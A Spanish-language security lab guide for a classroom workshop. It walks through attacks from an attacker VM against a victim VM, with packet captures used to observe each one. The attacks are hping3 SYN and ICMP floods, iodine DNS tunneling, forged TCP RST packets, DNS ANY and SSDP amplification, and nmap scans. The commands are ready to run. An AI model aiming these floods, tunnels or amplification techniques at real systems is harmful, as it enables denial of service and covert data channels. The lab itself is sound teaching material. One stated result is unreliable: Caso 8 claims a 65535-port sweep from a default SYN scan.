# Lab de tráfico en vivo — Taller 2 Mecanismos de Seguridad

## Topología

| Host | IP | Rol |
|---|---|---|
| Windows (tú) | 192.168.62.1 | Observador |
| VM1 `servidor` | 192.168.62.20 / .53 | Víctima + DNS reflector |
| VM2 `atacante` | 192.168.62.100 | Atacante |

## Conexión

```powershell
# VM1
ssh lab@192.168.62.20

# VM2
ssh atacante@192.168.62.100
```

## Captura en tiempo real (VM1 → Wireshark Windows)

```powershell
ssh lab@192.168.62.20 "sudo tcpdump -i enp0s3 -U -w - 'not port 22'" | wireshark -k -i -
```

O directamente en VM1:
```bash
sudo tcpdump -i enp0s3 -n [filtro]
```

---

## Caso 1 — TCP SYN Flood

**VM1 — captura:**
```bash
sudo tcpdump -i enp0s3 -n 'tcp[tcpflags] & tcp-syn != 0 and not tcp[tcpflags] & tcp-ack != 0'
```

**VM2 — ataque:**
```bash
sudo hping3 -S -p 80 --flood 192.168.62.20
```

**Qué observar:** miles de SYN por segundo desde 192.168.62.100, sin ACK de respuesta completa.

---

## Caso 2 — DNS Tunneling

**Requisito:** iodine instalado en VM1 y VM2.

**VM1 — iniciar servidor túnel:**
```bash
sudo systemctl stop named
sudo sysctl -w net.ipv4.ip_forward=1
sudo iodined -f -c -P lab123 10.0.0.1 t.lab
```

**VM1 — captura (segunda terminal):**
```bash
sudo tcpdump -i enp0s3 -n udp port 53 -A
```

**VM2 — conectar túnel (forzar modo DNS):**
```bash
sudo iodine -f -r -P lab123 192.168.62.53 t.lab
```

**VM2 — generar tráfico por el túnel:**
```bash
ping -c 10 10.0.0.1
```

**Qué observar:** consultas DNS tipo NULL con subdominios largos en base64 (ej: `aabbccdd1122.t.lab`), muchas consultas por ping, alta entropía en las etiquetas.

**Al terminar — restaurar BIND9 en VM1:**
```bash
sudo systemctl start named
```

---

## Caso 3 — Servicios expuestos

**VM2 — fingerprinting:**
```bash
sudo nmap -sV 192.168.62.20
```

**Qué observar:** puertos 21 (FTP vsftpd 3.0.5), 22 (SSH OpenSSH 10.2), 80 (Apache 2.4.66) con versiones exactas visibles. MySQL en 3306 solo escucha en loopback (correcto).

---

## Caso 4 — Anomalías IA/ML

No requiere VMs. Ejecutar desde Windows:
```powershell
python caso4_ml\anomaly_detector.py
```

---

## Caso 5 — TCP RST inesperados

**VM1 — captura:**
```bash
sudo tcpdump -i enp0s3 -n 'tcp[tcpflags] & tcp-rst != 0'
```

**VM2 — establecer conexión TCP:**
```bash
nc 192.168.62.20 80
```

**VM2 — segunda terminal, enviar RST simulando gateway:**
```bash
sudo hping3 -R -p 80 -c 5 192.168.62.20
```

**Qué observar:** paquetes RST `Flags [R]` desde 192.168.62.100 → 192.168.62.20:80, uno por segundo, sin handshake previo — simula gateway cortando conexiones inactivas.

---

## Caso 6 — UDP Amplificación DNS

**VM1 — captura:**
```bash
sudo tcpdump -i enp0s3 -n udp port 53
```

**VM2 — consulta amplificada:**
```bash
dig @192.168.62.53 google.com ANY
```

**Qué observar:** consulta ~60 bytes, respuesta ~1600 bytes (factor ×28). Verificado en vivo — dig devolvió 35 registros y 1614 bytes.

### Variante SSDP (factor ×9 a ×30)

**VM1 — servidor SSDP:**
```bash
cat << 'EOF' > /tmp/ssdp_server.py
import socket, struct

SSDP_ADDR = "239.255.255.250"
SSDP_PORT = 1900

RESPONSE = "\r\n".join([
    "HTTP/1.1 200 OK",
    "CACHE-CONTROL: max-age=1800",
    "DATE: Mon, 07 Dec 2026 00:00:00 GMT",
    "EXT:",
    "LOCATION: http://192.168.62.20:5000/rootDesc.xml",
    "SERVER: Ubuntu/26.04 UPnP/1.0 MiniUPnPd/2.1",
    "ST: upnp:rootdevice",
    "USN: uuid:Lab-SSDP-Reflector::upnp:rootdevice",
    "X-User-Agent: redsonic",
    "", ""
]) * 10  # aumentar para mayor factor

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
sock.bind(("", SSDP_PORT))

mreq = struct.pack("4s4s", socket.inet_aton(SSDP_ADDR), socket.inet_aton("0.0.0.0"))
sock.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP, mreq)

print(f"SSDP escuchando en {SSDP_PORT}...")
while True:
    data, addr = sock.recvfrom(1024)
    if b"M-SEARCH" in data:
        req_size = len(data)
        resp_size = len(RESPONSE.encode())
        print(f"M-SEARCH desde {addr[0]} | req={req_size}B resp={resp_size}B factor=x{resp_size//req_size}")
        sock.sendto(RESPONSE.encode(), addr)
EOF
sudo python3 /tmp/ssdp_server.py
```

**VM2 — M-SEARCH:**
```bash
echo -e "M-SEARCH * HTTP/1.1\r\nHOST:239.255.255.250:1900\r\nMAN:\"ssdp:discover\"\r\nMX:1\r\nST:ssdp:all\r\n\r\n" | nc -u -w1 192.168.62.20 1900
```

**Qué observar:** req=91B, resp=834B+ (factor ×9 con *3, ×30 con *10).

---

## Caso 7 — ICMP atípico

**VM1 — captura:**
```bash
sudo tcpdump -i enp0s3 -n icmp
```

**VM2 — ataque:**
```bash
sudo hping3 --icmp -d 1472 --flood 192.168.62.20
```

**Qué observar:** Echo Request de 1472 bytes a alta tasa, sin Echo Reply. Verificado en vivo.

---

## Caso 8 — Escaneo de puertos

**VM1 — captura:**
```bash
sudo tcpdump -i enp0s3 -n 'tcp[tcpflags] & tcp-syn != 0'
```

**VM2 — escaneo:**
```bash
sudo nmap -sS 192.168.62.20
```

**Qué observar:** barrido secuencial de 65535 puertos, 7 responden SYN/ACK.
